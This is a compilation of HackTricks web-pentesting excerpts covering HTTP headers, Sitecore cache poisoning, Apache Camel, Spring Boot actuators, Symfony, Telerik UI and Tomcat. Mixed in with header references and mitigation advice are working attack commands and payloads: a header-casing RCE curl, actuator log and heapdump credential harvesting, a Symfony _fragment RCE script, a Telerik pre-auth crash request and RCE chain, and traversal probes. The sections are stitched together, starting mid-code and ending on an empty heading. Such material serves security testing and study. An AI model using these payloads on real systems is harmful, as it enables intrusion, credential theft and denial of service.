public virtual string GetCacheKey(){ SiteContext site = Sitecore.Context.Site; if (this.Cacheable && (site == null || site.CacheHtml) && !this.SkipCaching()){ string key = this.CachingID.Length > 0 ? this.CachingID : this.CacheKey; if (key.Length > 0){ string k = key + "_#lang:" + Language.Current.Name.ToUpperInvariant(); if (this.VaryByData) k += ResolveDataKeyPart(); if (this.VaryByDevice) k += "_#dev:" + Sitecore.Context.GetDeviceName(); if (this.VaryByLogin) k += "_#login:" + Sitecore.Context.IsLoggedIn; if (this.VaryByUser) k += "_#user:" + Sitecore.Context.GetUserName(); if (this.VaryByParm) k += "_#parm:" + this.Parameters; if (this.VaryByQueryString && site?.Request != null) k += "_#qs:" + MainUtil.ConvertToString(site.Request.QueryString, "=", "&"); if (this.ClearOnIndexUpdate) k += "_#index"; return k; } } return string.Empty; }
```

Example targeted poisoning for a known sublayout:

```
__PARAMETERS=AddToCache("/layouts/Sample+Sublayout.ascx_%23lang:EN_%23login:False_%23qs:_%23index","<html>…attacker HTML…</html>")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
```

> Source: HackTricks

---

## Cache Headers

**Server Cache Headers**: - **`X-Cache`** in the response may have the value **`miss`** when the request wasn't cached and the value **`hit`** when it is cached - Similar behaviour in the header **`Cf-Cache-Status`** - **`Cache-Control`** indicates if a resource is being cached and when will be the next time the resource will be cached again: `Cache-Control: public, max-age=1800` - **`Vary`** is often used in the response to **indicate additional headers** that are treated as **part of the cache key** even if they are normally unkeyed. - **`Age`** defines the times in seconds the object has been in the proxy cache. - **`Server-Timing: cdn-cache; desc=HIT`** also indicates that a resource was cached **Browser and legacy cache headers**: - `Clear-Site-Data`: Header to indicate the cache that should be removed: `Clear-Site-Data: "cache", "cookies"` - `Expires`: Contains date/time when the response should expire: `Expires: Wed, 21 Oct 2015 07:28:00 GMT` - `Pragma: no-cache` is a deprecated HTTP/1.0 request directive retained for compatibility; its response semantics were never a reliable substitute for `Cache-Control: no-cache`. - `Warning` historically carried cache/status warnings …

> Source: HackTricks

---

## Conditionals

- **`Last-Modified`** is a response validator containing the origin server's selected modification time for the representation. Clients can send that value in `If-Modified-Since` or `If-Unmodified-Since`; coarse or synthetic timestamps and clock behavior can affect its reliability. - **`If-Modified-Since`** asks for the representation only if it changed after the supplied date; otherwise a successful conditional `GET`/`HEAD` normally receives `304`. **`If-Unmodified-Since`** instead requires that the resource has not changed and otherwise normally produces `412` for a state-changing request. - **`If-Match`** requires a current entity-tag match, while **`If-None-Match`** requires no match. For `GET`/`HEAD`, a failed `If-None-Match` condition normally returns `304`; for other methods it returns `412`. - Entity-tag generation is implementation-specific. For example, `W/"37-eL2g8DEyqntYlaLp5XLInBWsjWI"` is a weak validator from a particular framework; its syntax alone does not prove that the value is SHA-1 or that `37` represents a byte count.

> Source: HackTricks

---

## Controls

- **`Allow`**: This header is used to communicate the HTTP methods a resource can handle. For example, it might be specified as `Allow: GET, POST, HEAD`, indicating that the resource supports these methods. - **`Expect`**: Utilized by the client to convey expectations that the server needs to meet for the request to be processed successfully. A common use case involves the `Expect: 100-continue` header, which signals that the client intends to send a large data payload. The client looks for a `100 (Continue)` response before proceeding with the transmission. This mechanism helps in optimizing network usage by awaiting server confirmation.

> Source: HackTricks

---

## Downloads

- The **`Content-Disposition`** header in HTTP responses directs whether a file should be displayed **inline** (within the webpage) or treated as an **attachment** (downloaded). For instance:

```
Content-Disposition: attachment; filename="filename.jpg"
```

This means the file named "filename.jpg" is intended to be downloaded and saved.

> Source: HackTricks

---

## Header Name Casing Bypass

HTTP field names are **case-insensitive** (RFC 9110 §5.1). Nevertheless, custom middleware, security filters, or business logic sometimes compare the literal header name without normalizing its case. If a filter is case-sensitive but the downstream consumer is compliant and case-insensitive, an attacker may bypass the filter with different capitalization. Typical situations where this mistake appears: * Custom allow/deny lists that try to block “dangerous” internal headers before the request reaches a sensitive component. * In-house implementations of reverse-proxy pseudo-headers (e.g. `X-Forwarded-For` sanitisation). * Frameworks that expose management / debug endpoints and rely on header names for authentication or command selection.

> Source: HackTricks

---

## Detection & Mitigation

* Normalise all header names to a single case (usually lowercase) **before** performing allow/deny comparisons. * Reject suspicious duplicates: if both `Header:` and `HeAdEr:` are present, treat it as an anomaly. * Use a positive allow-list enforced **after** canonicalisation. * Protect management endpoints with authentication and network segmentation.

> Source: HackTricks

---

## Example: Apache Camel `exec` RCE (CVE-2025-27636)

In vulnerable versions of Apache Camel the *Command Center* routes try to block untrusted requests by stripping the headers `CamelExecCommandExecutable` and `CamelExecCommandArgs`. The comparison was done with `equals()` so only the exact lowercase names were removed.

```bash
# Bypass the filter by using mixed-case header names and execute `ls /` on the host curl "http://<IP>/command-center" \ -H "CAmelExecCommandExecutable: ls" \ -H "CAmelExecCommandArgs: /"
```

The headers reach the `exec` component unfiltered, resulting in remote command execution with the privileges of the Camel process.

> Source: HackTricks

---

## Headers that influence source or routing

Rewrite **IP source**: - `X-Originating-IP: 127.0.0.1` - `X-Forwarded-For: 127.0.0.1` - `X-Forwarded: 127.0.0.1` - `Forwarded-For: 127.0.0.1` - `X-Forwarded-Host: 127.0.0.1` - `X-Remote-IP: 127.0.0.1` - `X-Remote-Addr: 127.0.0.1` - `X-ProxyUser-Ip: 127.0.0.1` - `X-Original-URL: 127.0.0.1` - `Client-IP: 127.0.0.1` - `X-Client-IP: 127.0.0.1` - `X-Host: 127.0.0.1` - `True-Client-IP: 127.0.0.1` - `Cluster-Client-IP: 127.0.0.1` - `Via: 1.0 fred, 1.1 127.0.0.1` - `Connection: close, X-Forwarded-For` (Check hop-by-hop headers) Rewrite **location**: - `X-Original-URL: /admin/console` - `X-Rewrite-URL: /admin/console`

> Source: HackTricks

---

## Hop-by-Hop headers

A hop-by-hop header is a header which is designed to be processed and consumed by the proxy currently handling the request, as opposed to an end-to-end header. - `Connection: close, X-Forwarded-For`

> Source: HackTricks

---

## Message body information

- **`Content-Length`:** The size of the resource, in decimal number of bytes. - **`Content-Type`**: Indicates the media type of the resource - **`Content-Encoding`**: Used to specify the compression algorithm. - **`Content-Language`**: Describes the human language(s) intended for the audience, so that it allows a user to differentiate according to the users' own preferred language. - **`Content-Location`**: Indicates an alternate location for the returned data. These fields are often routine, but differences on a resource protected by `401` or `403` can become an oracle for hidden content.\ For example a combination of **`Range`** and **`Etag`** in a HEAD request can leak the content of the page via HEAD requests: - A request with the header `Range: bytes=20-20` and with a response containing `ETag: W/"1-eoGvPlkaxxP4HqHv6T3PNhV9g3Y"` is leaking that the SHA1 of the byte 20 is `ETag: eoGvPlkaxxP4HqHv6T3PNhV9g3Y`

> Source: HackTricks

---

## Safe patch-oracle detection with `Content-Encoding: identity`

When the dangerous value is known to crash the service, look for a **patch behavior oracle** instead of replaying the destructive request. A useful pattern is to send a benign body with `Content-Encoding: identity`:

```http
POST / HTTP/1.1 Host: target Content-Encoding: identity Content-Length: 10 AAAAAAAAAA
```

Why this is useful: - A **patched** target may reject **any** request that has both a body and a **non-empty** `Content-Encoding` header, often with **`415 Unsupported Media Type`**. - A **vulnerable** target may still process the `identity` request normally and return app-specific codes such as `200`, `302`, `401`, or `404`. - If the response still fingerprints the product (for example via `Server`), you can often turn this into a **production-safe vulnerable/patched detector** without ever sending the crashing encoding. This pattern was useful in SolarWinds **Serv-U** (`<= 15.5.4.108`), where `POST` + body + `Content-Encoding: deflate` reached an unsafe in-memory deflate decompressor and reliably crashed the process, while the hotfix added a generic `415` gate for requests carrying a body plus any non-empty `Content-Encoding` header.

> Source: HackTricks

---

## Range requests

- **`Accept-Ranges`**: Indicates if the server supports range requests, and if so in which unit the range can be expressed. `Accept-Ranges: <range-unit>` - **`Range`**: Requests part of a representation. For example, `Range: bytes=80-100` asks for bytes 80 through 100 and can produce `206 Partial Content`. Removing `Accept-Encoding` often makes byte offsets easier to reason about. - If an attacker can inject a `Range` request header, a partial response may isolate reflected JavaScript or other bytes that were harmless in the complete representation. Exploitability depends on browser behavior, content type, and intermediary caching. - **`If-Range`**: Creates a conditional range request that is only fulfilled if the given etag or date matches the remote resource. Used to prevent downloading two ranges from incompatible version of the resource. - **`Content-Range`**: Indicates where in a full body message a partial message belongs.

> Source: HackTricks

---

## **Cross-Origin Embedder Policy (COEP) and Cross-Origin Opener Policy (COOP)**

COEP and COOP are essential for enabling cross-origin isolation, significantly reducing the risk of Spectre-like attacks. They control the loading of cross-origin resources and the interaction with cross-origin windows, respectively.

```
Cross-Origin-Embedder-Policy: require-corp Cross-Origin-Opener-Policy: same-origin-allow-popups
```

> Source: HackTricks

---

## **Cross-Origin Resource Policy (CORP) and Cross-Origin Resource Sharing (CORS)**

CORP is crucial for specifying which resources can be loaded by websites, mitigating cross-site leaks. CORS, on the other hand, allows for a more flexible cross-origin resource sharing mechanism, relaxing the same-origin policy under certain conditions.

```
Cross-Origin-Resource-Policy: same-origin Access-Control-Allow-Origin: https://example.com Access-Control-Allow-Credentials: true
```

> Source: HackTricks

---

## **HTTP Strict Transport Security (HSTS)**

Lastly, HSTS is a security feature that forces browsers to communicate with servers only over secure HTTPS connections, thereby enhancing privacy and security.

```
Strict-Transport-Security: max-age=3153600
```

> Source: HackTricks

---

## **Permissions-Policy (formerly Feature-Policy)**

Permissions-Policy allows web developers to selectively enable, disable, or modify the behaviour of certain browser features and APIs within a document. It is the successor to the now-deprecated `Feature-Policy` header. This header helps reduce the attack surface by restricting access to powerful features that could be abused.

```
Permissions-Policy: geolocation=(), camera=(), microphone=()
```

**Common directives:** | Directive | Description | | --- | --- | | `accelerometer` | Controls access to the Accelerometer sensor | | `camera` | Controls access to video input devices (webcam) | | `geolocation` | Controls access to the Geolocation API | | `gyroscope` | Controls access to the Gyroscope sensor | | `magnetometer` | Controls access to the Magnetometer sensor | | `microphone` | Controls access to audio input devices | | `payment` | Controls access to the Payment Request API | | `usb` | Controls access to the WebUSB API | | `fullscreen` | Controls access to the Fullscreen API | | `autoplay` | Controls whether media can autoplay | | `clipboard-read` | Controls access to read clipboard content | | `clipboard-write` | Controls access to write to the clipboard | **Syntax values:** - …

> Source: HackTricks

---

## **Trusted Types**

By enforcing Trusted Types through CSP, applications can be protected against DOM XSS attacks. Trusted Types ensure that only specifically crafted objects, compliant with established security policies, can be used in dangerous web API calls, thereby securing JavaScript code by default.

```javascript
// Feature detection if (window.trustedTypes && trustedTypes.createPolicy) { // Name and create a policy const policy = trustedTypes.createPolicy('escapePolicy', { createHTML: str => str.replace(/\</g, '&lt;').replace(/>/g, '&gt;'); }); }
```

```javascript
// Assignment of raw strings is blocked, ensuring safety. el.innerHTML = "some string" // Throws an exception. const escaped = policy.createHTML("<img src=x onerror=alert(1)>") el.innerHTML = escaped // Results in safe assignment.
```

> Source: HackTricks

---

## **X-Content-Type-Options**

This header prevents MIME type sniffing, a practice that could lead to XSS vulnerabilities. It ensures that browsers respect the MIME types specified by the server.

```
X-Content-Type-Options: nosniff
```

> Source: HackTricks

---

## **X-Frame-Options**

To combat clickjacking, this header restricts how documents can be embedded in `<frame>`, `<iframe>`, `<embed>`, or `<object>` tags, recommending all documents to specify their embedding permissions explicitly.

```
X-Frame-Options: DENY
```

> Source: HackTricks

---

## The Expect header

An HTTP/1.1 client can send `Expect: 100-continue`; the server may answer with `HTTP/1.1 100 Continue` before the client sends the request body. Differences in how frontends and backends handle the expectation and body can expose desynchronization bugs. Interesting observed results of `Expect: 100-continue` testing include: - A `HEAD` request with a body can make an implementation wait for bytes or time out when its message-framing assumptions differ from the peer's. - Some server chains have returned unexpected socket data, leaked secrets, or failed to strip a header consistently. - A backend that returns an error before consuming a body while the frontend still forwards it can create a `0.CL`/`CL.0`-style desynchronization: the leftover body is interpreted as the next request. - Obfuscated values such as `Expect: y 100-continue` can exercise a different frontend/backend parsing path. - Once request and response queues are out of sync, a response intended for one user can be assigned to another request. Validate suspected behavior with harmless canary requests rather than real victim traffic. For more info about HTTP Request Smuggling check:

> Source: HackTricks

---

## Abusing Actuator loggers/logging to capture credentials

If `management.endpoints.web.exposure.include` allows it and `/actuator/loggers` is exposed, you can dynamically increase log levels to DEBUG/TRACE for packages that handle authentication and request processing. Combined with readable logs (via `/actuator/logfile` or known log paths), this can leak credentials submitted during login flows (e.g., Basic-Auth headers or form parameters). - Enumerate and crank up sensitive loggers: ```bash # List available loggers curl -s http://target/actuator/loggers | jq . # Enable very verbose logs for security/web stacks (adjust as needed) curl -s -X POST http://target/actuator/loggers/org.springframework.security \ -H 'Content-Type: application/json' -d '{"configuredLevel":"TRACE"}' curl -s -X POST http://target/actuator/loggers/org.springframework.web \ -H 'Content-Type: application/json' -d '{"configuredLevel":"TRACE"}' curl -s -X POST http://target/actuator/loggers/org.springframework.cloud.gateway \ -H 'Content-Type: application/json' -d '{"configuredLevel":"TRACE"}' ``` - Find where logs are written and harvest: ```bash # If exposed, read from Actuator directly curl -s http://target/actuator/logfile | strings | grep -nE …
```

> Source: HackTricks

---

## **Additional Information:**

- A comprehensive list of default actuators can be found [here](https://github.com/artsploit/SecLists/blob/master/Discovery/Web-Content/spring-boot.txt). - The `/env` endpoint in Spring Boot 2.x uses JSON format for property modification, but the general concept remains the same.

> Source: HackTricks

---

## **Key Points:**

- Spring Boot Actuators register endpoints such as `/health`, `/trace`, `/beans`, `/env`, etc. In versions 1 to 1.4, these endpoints are accessible without authentication. From version 1.5 onwards, only `/health` and `/info` are non-sensitive by default, but developers often disable this security. - Certain Actuator endpoints can expose sensitive data or allow harmful actions: - `/dump`, `/trace`, `/logfile`, `/shutdown`, `/mappings`, `/env`, `/actuator/env`, `/restart`, and `/heapdump`. - In Spring Boot 1.x, actuators are registered under the root URL, while in 2.x, they are under the `/actuator/` base path.

> Source: HackTricks

---

## HeapDump secrets mining (credentials, tokens, internal URLs)

If `/actuator/heapdump` is exposed, you can usually retrieve a full JVM heap snapshot that frequently contains live secrets (DB creds, API keys, Basic-Auth, internal service URLs, Spring property maps, etc.). - Download and quick triage:

```bash
wget http://target/actuator/heapdump -O heapdump # Quick wins: look for HTTP auth and JDBC strings -a heapdump | grep -nE 'Authorization: Basic|jdbc:|password=|spring\.datasource|eureka\.client' # Decode any Basic credentials you find printf %s 'RXhhbXBsZUJhc2U2NEhlcmU=' | base64 -d
```

- Deeper analysis with VisualVM and OQL: - Open heapdump in VisualVM, inspect instances of `java.lang.String` or run OQL to hunt secrets:

```
select s.toString() from java.lang.String s where /Authorization: Basic|jdbc:|password=|spring\.datasource|eureka\.client|OriginTrackedMapPropertySource/i.test(s.toString())
```

- Automated extraction with JDumpSpider:

```bash
java -jar JDumpSpider-*.jar heapdump
```

Typical high-value findings: - Spring `DataSourceProperties` / `HikariDataSource` objects exposing `url`, `username`, `password`. - `OriginTrackedMapPropertySource` entries revealing `management.endpoints.web.exposure.include`, service ports, and embedded …

> Source: HackTricks

---

## Symfony

Symfony is one of the most widely-used PHP frameworks and regularly appears in assessments of enterprise, e-commerce and CMS targets (Drupal, Shopware, Ibexa, OroCRM … all embed Symfony components). This page collects offensive tips, common mis-configurations and recent vulnerabilities you should have on your checklist when you discover a Symfony application. > Historical note: A large part of the ecosystem still runs the **5.4 LTS** branch (EOL **November 2025**). Symfony **7.4** became the new LTS in **Nov 2025** and will receive security fixes until **Nov 2029**. Always verify the exact patch-level because many 2024‑2026 advisories were fixed only in micro releases.

> Source: HackTricks

---

## Useful offensive tooling

* **ambionics/symfony-exploits** – secret-fragment RCE, debugger routes discovery. * **phpggc** – Ready-made gadget chains for Symfony 1 & 2. * **sf-encoder** – small helper to compute `_fragment` HMAC (Go implementation).

> Source: HackTricks

---

## Calculate HMAC token for `/_fragment`

```bash
python - <<'PY' import sys, hmac, hashlib, urllib.parse as u secret = bytes.fromhex(sys.argv[1]) qs = u.quote_plus(sys.argv[2], safe='=&') print(hmac.new(secret, qs.encode(), hashlib.sha256).hexdigest()) PY deadbeef… "template=@App/evil&filter=raw&_format=html"
```

> Source: HackTricks

---

## Probe PATH_INFO bypass quickly (CVE-2025-64500)

```bash
curl -i -H 'PATH_INFO: admin/secret' https://target/index.php # If it returns protected content without redirect/auth, the Request normalization is vulnerable.
```

> Source: HackTricks

---

## RCE via exposed Symfony Console

If `bin/console` is reachable through `php-fpm` or direct CLI upload:

```bash
php bin/console about # confirm it works php bin/console cache:clear --no-warmup
```

Use deserialization gadgets inside the cache directory or write a malicious Twig template that will be executed on the next request.

> Source: HackTricks

---

## Spray UX attribute injection (CVE-2025-47946)

```twig
{# attacker-controlled attribute value #} <live:button {{ attributes|merge({'onclick':'alert(1)'}) }} />
```

If the rendered output echoes the attribute unescaped, XSS succeeds. Patch to 2.25.1+.

> Source: HackTricks

---

## APP_SECRET disclosure ➜ RCE via `/_fragment` (aka “secret-fragment”)

* **CVE-2019-18889** originally, but *still* appears on modern targets when debug is left enabled or `.env` is exposed. * Once you know the 32-char `APP_SECRET`, craft an HMAC token and abuse the internal `render()` controller to execute arbitrary Twig:

```python
# PoC – requires the secret import hmac, hashlib, requests, urllib.parse as u secret = bytes.fromhex('deadbeef…') payload = "" # RCE in Twig query = { 'template': '@app/404.html.twig', 'filter': 'raw', '_format': 'html', '_locale': 'en', 'globals[cmd]': 'id' } qs = u.urlencode(query, doseq=True) token = hmac.new(secret, qs.encode(), hashlib.sha256).hexdigest() r = requests.get(f"https://target/_fragment?{qs}&_token={token}") print(r.text)
```

* Excellent write-up & exploitation script: Ambionics blog (linked in References).

> Source: HackTricks

---

## Symfony 1 gadget chains (still found in legacy apps)

* `phpggc symfony/1 system id` produces a Phar payload that triggers RCE when an unserialize() happens on classes such as `sfNamespacedParameterHolder`. Check file-upload endpoints and `phar://` wrappers.

> Source: HackTricks

---

## PATH_INFO auth bypass – **CVE-2025-64500** (HttpFoundation)

* Affects versions below 5.4.50, 6.4.29 and 7.3.7. Path normalization could drop the leading `/`, breaking access-control rules that assume `/admin` etc. * Quick test: `curl -H 'PATH_INFO: admin/secret' https://target/index.php` → if it reaches admin routes without auth, you found it. * Patch by upgrading `symfony/http-foundation` or the full framework to the fixed patch level.

> Source: HackTricks

---

## MSYS2/Git-Bash argument mangling – **CVE-2026-24739** (Process)

* Affects versions below 5.4.51, 6.4.33, 7.3.11, 7.4.5 and 8.0.5 on Windows when PHP is run from MSYS2 (Git-Bash, mingw). `Process` fails to quote `=` leading to corrupted paths; destructive commands (`rmdir`, `del`) may target unintended dirs. * If you can upload a PHP script or influence Composer/CLI helpers that call `Process`, craft arguments with `=` (e.g. `E:/=tmp/delete`) to cause path re-write.

> Source: HackTricks

---

## Runtime env/argv injection – **CVE-2024-50340** (Runtime)

* When `register_argv_argc=On` and using non-SAPI runtimes, crafted query strings could flip `APP_ENV`/`APP_DEBUG` via `argv` parsing. Patched in 5.4.46/6.4.14/7.1.7. * Look for `/?--env=prod` or similar being accepted in logs.

> Source: HackTricks

---

## URL validation / open redirect – **CVE-2024-50345** (HttpFoundation)

* Special characters in the URI were not validated the same way browsers do, enabling redirect to attacker-controlled domains. Fixed in 5.4.46/6.4.14/7.1.7.

> Source: HackTricks

---

## Symfony UX attribute injection – **CVE-2025-47946**

* `symfony/ux-twig-component` & `symfony/ux-live-component` before **2.25.1** render `` without escaping → attribute injection/XSS. If the app lets users define component attributes (admin CMS, email templating) you can chain to script injection. * Update both packages to 2.25.1+. As a manual exploit, place JS in an attribute value passed to a custom component and trigger rendering.

> Source: HackTricks

---

## Windows Process Hijack – **CVE-2024-51736** (Process)

* The `Process` component searched the current working directory **before** `PATH` on Windows. An attacker able to upload `tar.exe`, `cmd.exe`, etc. in a writable web-root and trigger `Process` (e.g. file extraction, PDF generation) gains command execution. * Patched in 5.4.50, 6.4.14, 7.1.7.

> Source: HackTricks

---

## Session-Fixation – **CVE-2023-46733**

* Authentication guard reused an existing session ID after login. If an attacker sets the cookie **before** the victim authenticates, they hijack the account post-login.

> Source: HackTricks

---

## Twig sandbox XSS – **CVE-2023-46734**

* In applications that expose user-controlled templates (admin CMS, email builder) the `nl2br` filter could be abused to bypass the sandbox and inject JS.

> Source: HackTricks

---

## Finger-printing

* HTTP response headers: `X-Powered-By: Symfony`, `X-Debug-Token`, `X-Debug-Token-Link` or cookies starting with `sf_redirect`, `sf_session`, `MOCKSESSID`. * Source code leaks (`composer.json`, `composer.lock`, `/vendor/…`) often reveal the exact version:

```bash
curl -s https://target/vendor/composer/installed.json | jq '.[] | select(.name|test("symfony/")) | .name,.version'
```

* Public routes that only exist on Symfony: * `/_profiler` (Symfony **Profiler** & debug toolbar) * `/_wdt/<token>` (“Web Debug Toolbar”) * `/_error/{code}.{_format}` (pretty error pages) * `/app_dev.php`, `/config.php`, `/config_dev.php` (pre-4.0 dev front-controllers) * Wappalyzer, BuiltWith or ffuf/feroxbuster wordlists: `symfony.txt` → look for `/_fragment`, `/_profiler`, `.env`, `.htaccess`.

> Source: HackTricks

---

## Telerik UI for ASP.NET AJAX – Unsafe Reflection via WebResource.axd (type=iec)

> Pre‑auth constructor execution in Telerik UI for ASP.NET AJAX Image Editor cache handler enables universal DoS and, in many apps, pre‑auth RCE via target‑specific gadgets (CVE-2025-3600).

> Source: HackTricks

---

## Affected surface and quick discovery

- Check exposure: - GET /Telerik.Web.UI.WebResource.axd should return something other than 404/403 if the handler is wired. - Inspect web.config for handlers mapping to Telerik.Web.UI.WebResource.axd. - Do not rely on finding Telerik strings on `/` or login pages. Real products such as Sitecore often expose the handler without referencing it in the default HTML. - Triggering the vulnerable code path requires `type=iec`, `dkey=1`, and `prtype=<AssemblyQualifiedType>`. Example probe and generic trigger: ```http GET /Telerik.Web.UI.WebResource.axd?type=iec&dkey=1&prtype=Namespace.Type, Assembly ``` Notes: - Some PoCs use dtype; the implementation checks dkey=="1" for the download flow. - prtype must be assembly-qualified or resolvable in the current AppDomain. Useful code/operations checks: ```xml <add path="Telerik.Web.UI.WebResource.axd" type="Telerik.Web.UI.WebResource" verb="*" validate="false" /> <add name="Telerik_Web_UI_WebResource_axd" path="Telerik.Web.UI.WebResource.axd" type="Telerik.Web.UI.WebResource" verb="*" preCondition="integratedMode" /> ``` ```bash rg -n 'Telerik\.Web\.UI\.WebResource\.axd|Telerik\.Web\.UI\.WebResource' web.config **/*.config curl -skI …
```

> Source: HackTricks

---

## Affected versions

- Telerik UI for ASP.NET AJAX versions 2011.2.712 through 2025.1.218 (inclusive) are vulnerable. - Fixed in 2025.1.416 (released 2025-04-29). Patch immediately or remove/lock down the handler.

> Source: HackTricks

---

## Example pre‑auth RCE chain (Sitecore XP)

- Step 1 – Pre‑auth: Trigger a type whose static/instance ctor registers an insecure AssemblyResolve handler (e.g., Sitecore’s FolderControlSource in ControlFactory). - Step 2 – Post‑auth: Obtain write into a resolver-probed directory (e.g., via an auth bypass or weak upload) and plant a malicious DLL. - Step 3 – Pre‑auth: Use CVE‑2025‑3600 with a non-existent type and a traversal‑laden assembly name to force the resolver to load your planted DLL → code execution as the IIS worker. Trigger examples:

```http
# Load the insecure resolver (no auth on many setups) GET /-/xaml/Sitecore.Shell.Xaml.WebControl # Coerce the resolver via Telerik unsafe reflection GET /Telerik.Web.UI.WebResource.axd?type=iec&dkey=1&prtype=watchTowr.poc,+../../../../../../../../../watchTowr
```

> Source: HackTricks

---

## Fast version triage on legacy installs

If the same application also exposes the legacy `type=rau` handler, older Telerik tooling can still help you fingerprint the shared `Telerik.Web.UI.dll` version before attempting `type=iec` research. This does **not** exploit CVE-2025-3600 directly; it only reuses the fact that `rau` and `iec` live in the same assembly. Practical use: - If `type=rau` is reachable, use the classic major-version brute force from older RAU tooling to recover the exact `Telerik.Web.UI` assembly version. - Compare the recovered version against the vulnerable range (`2011.2.712` to `2025.1.218`) and the fixed build (`2025.1.416+`). - Treat `type=rau` absence as inconclusive. `iec` may still be exposed even when `rau` is disabled or filtered. Example with the legacy `CVE-2019-18935.py` helper:

```bash
for YEAR in $(seq 2011 2025); do echo -n "$YEAR: " python3 CVE-2019-18935.py -t -v "$YEAR" -p /dev/null \ -u 'https://target/Telerik.Web.UI.WebResource.axd?type=rau' 2>/dev/null | grep -oE "Telerik.Web.UI, Version=$YEAR\\.[0-9\\.]+" || echo done
```

Why this helps: - Enterprise apps often bundle stale Telerik builds for years. - Red teams can quickly distinguish "handler exposed" from "likely still on a …

> Source: HackTricks

---

## Telerik UI for ASP.NET AJAX – Unsafe Reflection via WebResource.axd (type=iec) — Mitigation

- Patch to Telerik UI for ASP.NET AJAX 2025.1.416 or later. - Remove or restrict exposure of Telerik.Web.UI.WebResource.axd where possible (WAF/rewrites). - Reject or strictly allowlist `prtype` server-side (the upgrade applies checks before instantiation). - Audit and harden custom AppDomain.AssemblyResolve handlers. Avoid building paths from args.Name without sanitization; prefer strong-named loads or whitelists. - Constrain upload/write locations and prevent DLL drops into probed directories. - Monitor for non-existent type load attempts to catch resolver abuse.

> Source: HackTricks

---

## Related techniques

- IIS post-exploitation, .NET key extraction, and in‑memory loaders: - ASP.NET ViewState deserialization and machineKey abuses:

> Source: HackTricks

---

## Root cause – unsafe reflection in ImageEditorCacheHandler

The Image Editor cache download flow constructs an instance of a type supplied in prtype and only later casts it to ICacheImageProvider and validates the download key. The constructor has already run when validation fails. Relevant decompiled flow ```csharp // entrypoint public void ProcessRequest(HttpContext context) { string text = context.Request["dkey"]; // dkey string text2 = context.Request.Form["encryptedDownloadKey"]; // download key ... if (this.IsDownloadedFromImageProvider(text)) // effectively dkey == "1" { ICacheImageProvider imageProvider = this.GetImageProvider(context); // instantiation happens here string key = context.Request["key"]; if (text == "1" && !this.IsValidDownloadKey(text2)) { this.CompleteAsBadRequest(context.ApplicationInstance); return; // cast/check happens after ctor has already run } using (EditableImage editableImage = imageProvider.Retrieve(key)) { this.SendImage(editableImage, context, text, fileName); } } } private ICacheImageProvider GetImageProvider(HttpContext context) { if (!string.IsNullOrEmpty(context.Request["prtype"])) { return RadImageEditor.InitCacheImageProvider( RadImageEditor.GetICacheImageProviderType(context.Request["prtype"]) …
```

> Source: HackTricks

---

## TL;DR

- Affected component/route: `Telerik.Web.UI.WebResource.axd` with query `type=iec` (Image Editor cache handler). It is exposed pre-authentication in many products. - Primitive: The attacker controls a type name (`prtype`). The handler resolves it with `Type.GetType()` and invokes `Activator.CreateInstance()` before verifying interface type safety. Any resolvable public parameterless .NET type constructor will run. - Impact: - Universal pre‑auth DoS with a .NET framework gadget (PowerShell WSMan finalizer). - Often elevates to pre‑auth RCE in real deployments by abusing app‑specific gadgets, especially insecure AppDomain.AssemblyResolve handlers. - Fix: Update to Telerik UI for ASP.NET AJAX 2025.1.416+ or remove/lock the handler.

> Source: HackTricks

---

## Universal DoS gadget (no app-specific gadgets required)

Class: System.Management.Automation.Remoting.WSManPluginManagedEntryInstanceWrapper in System.Management.Automation (PowerShell) has a finalizer that disposes an uninitialized handle, causing an unhandled exception when GC finalizes it. This reliably crashes the IIS worker process shortly after instantiation. One‑shot DoS request:

```http
GET /Telerik.Web.UI.WebResource.axd?type=iec&dkey=1&prtype=System.Management.Automation.Remoting.WSManPluginManagedEntryInstanceWrapper,+System.Management.Automation,+Version%3d3.0.0.0,+Culture%3dneutral,+PublicKeyToken%3d31bf3856ad364e35
```

Notes: - In a controlled lab, repeated requests can keep recycling the worker. You may observe the constructor in a debugger before the crash occurs during finalization. Avoid this destructive validation on production systems.

> Source: HackTricks

---

## Validation, hunting and DFIR notes

- Controlled-lab validation: send the DoS payload only against a disposable instance and watch for an application-pool recycle or unhandled exception tied to the WSMan finalizer. - Hunt in telemetry: - Requests to /Telerik.Web.UI.WebResource.axd with type=iec and odd prtype values. - Failed type loads and AppDomain.AssemblyResolve events. - Sudden w3wp.exe crashes/recycles following such requests.

> Source: HackTricks

---

## **Double URL Encoding**

In `mod_jk` versions before 1.2.23, CVE-2007-1860 allowed crafted, possibly double-encoded traversal through a prefix `JkMount` to reach protected pages. A historical probe for the management application is: `pathTomcat/%252E%252E/manager/html`.

> Source: HackTricks

---

## **Password Backtrace Disclosure**

An application-specific `/auth.jsp` may expose submitted credentials in a verbose exception or backtrace. This is not a standard Tomcat endpoint; treat it as a content-discovery and error-handling check.

> Source: HackTricks

---

## **Path Traversal Exploit**

In some [**vulnerable reverse-proxy mappings**](https://www.acunetix.com/vulnerabilities/web/tomcat-path-traversal-via-reverse-proxy-mapping/), path-parameter and normalization differences can expose protected Tomcat directories with a segment such as `/..;/`. So, for example, you might be able to **access the Tomcat manager** page by accessing: `www.vulnerable.com/lalala/..;/manager/html` **Another way** to bypass protected paths using this trick is to access `http://www.vulnerable.com/;param=value/manager/html`

> Source: HackTricks

---

## /examples

Apache Tomcat versions 4.x to 7.x include example scripts that are susceptible to information disclosure and cross-site scripting (XSS) attacks. These scripts, listed comprehensively, should be checked for unauthorized access and potential exploitation. Find [more info here](https://www.rapid7.com/db/vulnerabilities/apache-tomcat-example-leaks/) - /examples/jsp/num/numguess.jsp - /examples/jsp/dates/date.jsp - /examples/jsp/snp/snoop.jsp - /examples/jsp/error/error.html - /examples/jsp/sessions/carts.html - /examples/jsp/checkbox/check.html - /examples/jsp/colors/colors.html - /examples/jsp/cal/login.html - /examples/jsp/include/include.jsp - /examples/jsp/forward/forward.jsp - /examples/jsp/plugin/plugin.jsp - /examples/jsp/jsptoserv/jsptoservlet.jsp - /examples/jsp/simpletag/foo.jsp - /examples/jsp/mail/sendmail.jsp - /examples/servlet/HelloWorldExample - /examples/servlet/RequestInfoExample - /examples/servlet/RequestHeaderExample - /examples/servlet/RequestParamExample - /examples/servlet/CookieExample - /examples/servlet/JndiServlet - /examples/servlet/SessionExample - /tomcat-docs/appdev/sample/web/hello.jsp

> Source: HackTricks

---

## Discovery

